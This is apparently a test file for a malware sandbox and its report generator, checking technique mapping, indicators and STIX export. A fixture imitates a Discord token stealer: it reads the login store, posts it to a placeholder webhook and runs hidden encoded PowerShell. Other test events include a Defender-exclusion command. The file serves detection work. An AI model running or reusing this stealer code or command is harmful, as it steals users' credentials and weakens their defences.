import test from "node:test";
import assert from "node:assert/strict";
import { checkFiles } from "../core/files.js";
import { buildReport, reportToJson, reportToStix, tacticGroups } from "../core/report.js";
import { runInFakePc } from "../sandbox/run.js";

const time = new Date("2026-01-02T03:04:05Z");
const event = (kind, title, detail = "", severity = 0) => ({ kind, title, detail, severity });
const built = (events, extra = {}) => buildReport({ name: "a.exe", runs: [{ name: "a.exe", result: { supported: true, verdict: "suspicious", events } }], time, ...extra });
const ids = (report) => report.techniques.map((technique) => technique.id);

const STEALER = `const fs = require("fs"), https = require("https"), cp = require("child_process");
const login = fs.readFileSync(process.env.APPDATA + "\\\\discord\\\\Local Storage\\\\leveldb\\\\000005.ldb", "utf8");
const request = https.request("https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz", { method: "POST" });
request.write(JSON.stringify({ content: login })); request.end();
cp.exec('cmd /c start "" powershell -w hidden -enc aQB3AHIAIABoAHQAdABwAHMAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGkAbgB2AGEAbABpAGQA');
fs.writeFileSync(process.env.TEMP + "\\\\helper.exe", "MZ");`;

async function fullCheck(name, text) {
  const { report, tree, programs } = await checkFiles(name, new TextEncoder().encode(text));
  const runs = [];
  for (const program of programs) runs.push({ name: program.name, path: program.path, result: await runInFakePc(program.name, program.bytes, { files: program.files, parts: program.parts }) });
  return buildReport({ report, tree, runs, time });
}

test("a stealer imitation gives techniques, a process tree, files, network and indicators", async () => {
  const report = await fullCheck("nitro.js", STEALER);
  assert.equal(report.verdict, "danger");
  for (const id of ["T1528", "T1567.004", "T1059.001", "T1027.010", "T1564.003"]) assert.ok(ids(report).includes(id), id);
  const shell = report.processes[0].children[0];
  assert.equal(shell.image, "cmd");
  assert.equal(shell.children[0].image, "powershell");
  assert.match(shell.children[0].notes.join(), /example\.invalid/);
  assert.ok(report.files.some((file) => file.program && /helper\.exe$/.test(file.path)));
  assert.deepEqual(report.network[0].stolen, ["your Discord login"]);
  const discord = report.indicators.filter((entry) => entry.value.includes("discord.com"));
  assert.equal(discord.find((entry) => entry.type === "url").block, true);
  assert.equal(discord.find((entry) => entry.type === "domain").block, false);
  assert.equal(JSON.parse(reportToJson(report)).format, "decoypc-report");
});

test("an ordinary script gives no unusual techniques and nothing to block", async () => {
  const report = await fullCheck("notes.js", `require("fs").writeFileSync("out.txt", "hello"); console.log("done");`);
  assert.equal(report.verdict, "nothing");
  assert.deepEqual(report.techniques, []);
  assert.ok(report.indicators.every((entry) => !entry.block));
});

test("common actions of normal programs are not marked as unusual", () => {
  const report = built([event("info", "Read the computer name"), event("info", "Listed running programs"), event("registry", "Changed the registry", "HKCU\\Software\\App\\Seen = 1"), event("network", "Tried to connect", "https://update.example.invalid/v", 1)], { verdict: "nothing" });
  assert.ok(ids(report).includes("T1082"));
  assert.ok(report.techniques.every((technique) => !technique.unusual));
  assert.ok(report.indicators.every((entry) => !entry.block));
});

test("events are sorted into registry, services, tasks and injected programs", () => {
  const report = built([
    event("startup", "Set itself to start with Windows", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater = C:\\x.exe", 2),
    event("startup", "Set itself to start with Windows", "Scheduled task Updater: C:\\x.exe", 2),
    event("injection", "Started a program frozen, a common step before hiding code in it", "C:\\Windows\\explorer.exe", 2),
    event("injection", "Wrote code into another program", "C:\\Windows\\explorer.exe", 3),
    event("evasion", "Erased the Windows event log to hide its traces", "", 2),
    event("tamper", "Tried to weaken Windows Defender", "powershell Add-MpPreference -ExclusionPath C:\\", 3),
  ]);
  for (const id of ["T1547.001", "T1053.005", "T1055.012", "T1055", "T1685.005", "T1685"]) assert.ok(ids(report).includes(id), id);
  assert.equal(report.registry[0].name, "Updater");
  assert.equal(report.registry[0].startsWithWindows, true);
  const victim = report.processes[0].children.find((node) => /explorer/.test(node.image));
  assert.equal(victim.notes.length, 2);
  assert.ok(tacticGroups(report).some((group) => group.label === "How it stays"));
});

test("own network and local addresses are not listed", () => {
  const report = built([event("network", "Tried to connect", "192.168.1.5:80", 1), event("network", "Tried to connect", "127.0.0.1:9000", 1), event("network", "Tried to connect", "203.0.113.9:4444", 1)]);
  assert.deepEqual(report.network.map((contact) => contact.host), ["203.0.113.9"]);
});

test("the STIX export is a complete bundle and never says that a file is safe", async () => {
  const bundle = await reportToStix(await fullCheck("nitro.js", STEALER));
  const known = new Set(bundle.objects.map((object) => object.id));
  assert.equal(known.size, bundle.objects.length);
  for (const object of bundle.objects) {
    assert.match(object.id, new RegExp(`^${object.type}--[0-9a-f]{8}-[0-9a-f]{4}-[45][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$`));
    for (const [key, value] of Object.entries(object)) if (/_refs?$/.test(key)) for (const id of [value].flat()) assert.ok(known.has(id), `${key} ${id}`);
  }
  assert.equal(bundle.objects.find((object) => object.type === "malware-analysis").result, "malicious");
  const clean = await reportToStix(await fullCheck("notes.js", "console.log(1)"));
  assert.equal(clean.objects.find((object) => object.type === "malware-analysis").result, "unknown");
  assert.ok(!clean.objects.some((object) => object.type === "malware" || object.type === "indicator"));
});

test("known addresses get the ids that the STIX standard asks for", async () => {
  const bundle = await reportToStix(built([event("network", "Tried to connect", "198.51.100.3:80", 1)]));
  assert.equal(bundle.objects.find((object) => object.type === "ipv4-addr").id, "ipv4-addr--28bb3599-77cd-5a82-a950-b5bc3caf07c4");
});

test("a program that could not run is listed with the reason", () => {
  const report = buildReport({ name: "a.exe", runs: [{ name: "a.exe", result: { supported: false, reason: "64-bit driver" } }], time });
  assert.equal(report.notRun[0].reason, "64-bit driver");
  assert.equal(report.processes.length, 0);
});
